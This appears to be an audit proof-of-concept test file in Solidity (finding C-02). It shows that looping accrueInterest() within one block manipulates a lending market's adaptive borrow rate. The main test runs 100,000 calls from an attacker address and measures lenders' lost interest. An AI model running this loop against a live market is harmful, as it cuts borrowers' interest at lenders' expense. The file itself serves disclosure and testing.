// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.24;
import "./BaseC.sol";

/// C-02: the adaptive IRM measures elapsed time from the 4-second-rounded epoch (marketEpoch << 2),
/// but stores the adapted rateAtTarget on every accrual. Whenever block.timestamp % 4 != 0, every extra
/// accrual in the same block re-applies up to 3 seconds of adaptation although no time passed.
/// Anyone can loop accrueInterest() and move rateAtTarget (hence the borrow rate) at will.
contract C02_RateAtTargetSameEpoch is BaseC {
    TokenId t;

    function setUp() public {
        _deploy();
        _fund(plp, 100e18);
        _fund(alice, 1000e18);
        // alice borrows ~30 of token0 liquidity: utilization well below the 66.7% target -> err < 0
        t = _leg(_base(), 0, 0, 0, 5000, 10);
        _mint(alice, _list1(t), t, 330e18, 0);
        // first accruals so that rateAtTarget is initialised
        vm.warp(block.timestamp + 12);
        ct0.accrueInterest();
        vm.warp(block.timestamp + 12);
        ct0.accrueInterest();
    }

    function test_C02_loopAccrueMovesRateWithNoTimeElapsed() public {
        // a timestamp with ts % 4 == 3 (every Ethereum mainnet block: genesis 1606824023 + 12*slot)
        uint256 ts = block.timestamp + 12;
        ts = ts - (ts % 4) + 3;
        vm.warp(ts);
        ct0.accrueInterest(); // the "honest" first accrual of this block

        // control: same market left alone for 30 days
        uint256 snap = vm.snapshotState();
        vm.warp(ts + 30 days);
        uint256 controlOwed = ct0.owedInterest(alice);
        emit log_named_uint("alice interest owed after 30d (control)", controlOwed);
        vm.revertToState(snap);

        (, , , uint256 util) = ct0.getPoolData();
        uint256 rat0 = ct0.rateAtTarget();
        uint256 rate0 = ct0.interestRate();
        uint256 idx0 = ct0.borrowIndex();
        emit log_named_uint("utilization (10000 = 100%)", util);
        emit log_named_uint("rateAtTarget before (per sec, WAD)", rat0);
        emit log_named_uint("borrow rate before (per sec, WAD)", rate0);

        // attacker (no position, no deposit needed) just calls accrueInterest() repeatedly in the same block
        address attacker = address(0xBAD);
        uint256 g = gasleft();
        vm.startPrank(attacker);
        for (uint256 i; i < 100_000; ++i) ct0.accrueInterest();
        vm.stopPrank();
        g = g - gasleft();

        assertEq(block.timestamp, ts, "no time passed");
        assertEq(ct0.borrowIndex(), idx0, "no interest accrued in between");
        uint256 rat1 = ct0.rateAtTarget();
        uint256 rate1 = ct0.interestRate();
        emit log_named_uint("rateAtTarget after 100k calls, same block", rat1);
        emit log_named_uint("borrow rate after", rate1);
        emit log_named_uint("gas per call", g / 100_000);

        // rate at target fell by more than 20% in zero seconds (time-based adaptation would give 0%)
        assertLt(rat1 * 100, rat0 * 80);
        assertLt(rate1 * 100, rate0 * 80);

        // end impact: interest the borrower owes over the next 30 days, manipulated market
        vm.warp(ts + 30 days);
        uint256 owedAttack = ct0.owedInterest(alice);
        emit log_named_uint("alice interest owed after 30d (manipulated)", owedAttack);
        assertLt(owedAttack * 100, controlOwed * 80, "borrower pays >20% less interest; lenders lose it");
        // harm in numbers: interest lenders should receive over 30 days (control) vs after the loop
        emit log_named_uint("lenders' interest lost over 30d (token0 wei)", controlOwed - owedAttack);
        assertEq(controlOwed - owedAttack, 146724448100356830, "lenders lose 0.1467 token0 of 0.6369 owed (23.04%)");
    }

    /// same loop, 2 calls only: shows a single extra accrual in the same block already adds 3 s of adaptation
    function test_C02_oneExtraCallAddsThreeSeconds() public {
        uint256 ts = block.timestamp + 12;
        ts = ts - (ts % 4) + 3;
        vm.warp(ts);
        ct0.accrueInterest();
        uint256 a = ct0.rateAtTarget();
        ct0.accrueInterest();
        uint256 b = ct0.rateAtTarget();
        ct0.accrueInterest();
        uint256 c = ct0.rateAtTarget();
        assertLt(b, a);
        assertLt(c, b);
        // control: on a timestamp that is a multiple of 4 extra calls do nothing
        vm.warp(ts + 1);
        ct0.accrueInterest();
        uint256 d = ct0.rateAtTarget();
        ct0.accrueInterest();
        assertEq(ct0.rateAtTarget(), d);
    }
}
